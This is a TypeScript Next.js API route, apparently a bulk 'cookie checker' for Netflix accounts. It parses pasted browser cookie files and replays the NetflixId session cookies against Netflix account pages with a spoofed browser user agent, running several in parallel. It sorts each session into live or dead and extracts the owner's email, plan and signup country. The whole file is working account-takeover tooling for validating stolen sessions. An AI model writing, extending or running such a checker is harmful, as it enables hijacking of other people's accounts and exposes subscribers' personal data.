import { NextRequest, NextResponse } from 'next/server';

export const runtime = 'nodejs';
export const maxDuration = 60;
export const dynamic = 'force-dynamic';

// ─── Types ───
interface CookieInfo {
  email?: string;
  plan?: string;
  quality?: string;
  country?: string;
}

interface CheckResult {
  filename: string;
  status: 'LIVE' | 'DEAD' | 'INVALID' | 'ERROR' | 'UNKNOWN';
  message: string;
  info: CookieInfo;
}

// ─── Parser ───
function parseCookies(text: string): Record<string, string> {
  const cookies: Record<string, string> = {};
  for (const line of text.split('\n')) {
    const trimmed = line.trim();
    if (!trimmed || trimmed.startsWith('#')) continue;
    const parts = trimmed.split('\t');
    if (parts.length >= 7) {
      cookies[parts[5]] = parts[6];
    }
  }
  return cookies;
}

function extractJsonValue(text: string, key: string): string | undefined {
  const token = `"${key}":"`;
  const idx = text.indexOf(token);
  if (idx === -1) return undefined;
  const start = idx + token.length;
  const end = text.indexOf('"', start);
  return end === -1 ? undefined : text.slice(start, end);
}

function normalizePlan(value: string): string | undefined {
  const low = value.trim().toLowerCase();
  if (low.includes('premium')) return 'Premium';
  if (low.includes('standard')) return 'Standard';
  if (low.includes('mobile')) return 'Mobile';
  if (low.includes('basic')) return 'Basic';
  return value.trim();
}

function qualityFromPlan(plan?: string): string | undefined {
  if (!plan) return undefined;
  const low = plan.toLowerCase();
  if (low.includes('premium')) return '4K';
  if (low.includes('standard')) return 'HD';
  return 'SD';
}

function isLanguageLabel(value: string): boolean {
  const terms = ['english', 'português', 'portugues', 'español', 'spanish',
    'français', 'french', 'deutsch', 'german', 'italiano', 'japanese',
    'korean', 'brazil', 'brasil', 'latin america', 'latam', 'pt-br', 'ptbr'];
  return terms.some(t => value.toLowerCase().includes(t));
}

function extractPlan(text: string): string | undefined {
  const keys = ['planName', 'planDescription', 'planNickname', 'membershipLevel',
    'customerPlan', 'planType', 'planLabel', 'packageLabel', 'videoQuality', 'resolution'];
  for (const key of keys) {
    const val = extractJsonValue(text, key);
    if (val) {
      const plan = normalizePlan(val);
      if (plan && !isLanguageLabel(plan)) return plan;
    }
  }
  const simple = ['Premium With Ads', 'Standard With Ads', 'Mobile With Ads',
    'Premium', 'Standard', 'Mobile', 'Basic'];
  for (const p of simple) {
    if (text.toLowerCase().includes(p.toLowerCase())) return normalizePlan(p);
  }
  const m = text.match(/"(Basic|Standard|Premium|Mobile|Standard With Ads|Premium With Ads|Mobile With Ads)"/);
  if (m) return normalizePlan(m[1]);
  return undefined;
}

function extractAccountInfo(text: string): CookieInfo {
  const info: CookieInfo = {};
  info.email = extractJsonValue(text, 'userEmail');
  info.plan = extractPlan(text);
  info.quality = qualityFromPlan(info.plan);
  info.country = extractJsonValue(text, 'countryOfSignup');
  return info;
}

// ─── Checker ───
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';

async function checkSingleCookie(content: string, filename: string): Promise<CheckResult> {
  const cookies = parseCookies(content);
  if (!cookies.NetflixId && !cookies.SecureNetflixId) {
    return { filename, status: 'INVALID', message: 'Missing NetflixId', info: {} };
  }

  const cookieHeader = Object.entries(cookies)
    .map(([k, v]) => `${k}=${v}`)
    .join('; ');

  try {
    // Check 1: YourAccount
    const r1 = await fetch('https://www.netflix.com/YourAccount', {
      headers: { 'User-Agent': UA, 'Cookie': cookieHeader },
      redirect: 'manual',
      signal: AbortSignal.timeout(20000),
    });

    if (r1.status === 200) {
      const text = await r1.text();
      const info = extractAccountInfo(text);
      if (info.email || text.includes('profileName') || text.includes('memberSince')) {
        return { filename, status: 'LIVE', message: 'Active account', info };
      }
    }

    if (r1.status === 302) {
      const loc = r1.headers.get('Location') || '';
      if (loc.includes('/login')) {
        return { filename, status: 'DEAD', message: 'Expired - redirect to login', info: {} };
      }
    }

    // Check 2: Browse fallback
    const r2 = await fetch('https://www.netflix.com/browse', {
      headers: { 'User-Agent': UA, 'Cookie': cookieHeader },
      redirect: 'manual',
      signal: AbortSignal.timeout(20000),
    });

    if (r2.status === 200) {
      const text = await r2.text();
      if (text.toLowerCase().includes('profiles')) {
        const info = extractAccountInfo(text);
        return { filename, status: 'LIVE', message: 'Active', info };
      }
    }

    if (r2.status === 302) {
      const loc = r2.headers.get('Location') || '';
      if (loc.includes('/login')) {
        return { filename, status: 'DEAD', message: 'Expired', info: {} };
      }
    }

    return { filename, status: 'UNKNOWN', message: `HTTP ${r1.status}`, info: {} };
  } catch (e: any) {
    if (e.name === 'TimeoutError' || e.message?.includes('timeout')) {
      return { filename, status: 'ERROR', message: 'Timeout', info: {} };
    }
    return { filename, status: 'ERROR', message: String(e).slice(0, 80), info: {} };
  }
}

// ─── Route Handler ───
export async function POST(request: NextRequest) {
  const formData = await request.formData();

  const cookieText = formData.get('cookie_text') as string | null;
  const threads = Math.min(parseInt(formData.get('threads') as string) || 5, 10);

  // Collect cookies to check
  const toCheck: Array<{ filename: string; content: string }> = [];

  // From paste
  if (cookieText?.trim()) {
    const blocks = cookieText.split(/\n?={3,}\n?/);
    blocks.forEach((block, i) => {
      const trimmed = block.trim();
      if (trimmed && trimmed.includes('.netflix.com')) {
        toCheck.push({ filename: `pasted_${i + 1}.txt`, content: trimmed });
      }
    });
  }

  if (toCheck.length === 0) {
    return NextResponse.json({ error: 'Tidak ada cookie Netflix ditemukan.' }, { status: 400 });
  }

  // Run checks with limited concurrency
  const results: CheckResult[] = [];
  let live = 0, dead = 0, error = 0;

  // Process in batches
  for (let i = 0; i < toCheck.length; i += threads) {
    const batch = toCheck.slice(i, i + threads);
    const batchResults = await Promise.all(
      batch.map(({ filename, content }) => checkSingleCookie(content, filename))
    );
    for (const r of batchResults) {
      results.push(r);
      if (r.status === 'LIVE') live++;
      else if (r.status === 'DEAD') dead++;
      else error++;
    }
  }

  // Sort: LIVE first, then DEAD, then others
  results.sort((a, b) => {
    const order = (s: string) => s === 'LIVE' ? 0 : s === 'DEAD' ? 1 : 2;
    return order(a.status) - order(b.status) || a.filename.localeCompare(b.filename);
  });

  return NextResponse.json({
    total: results.length,
    live,
    dead,
    error,
    results,
  });
}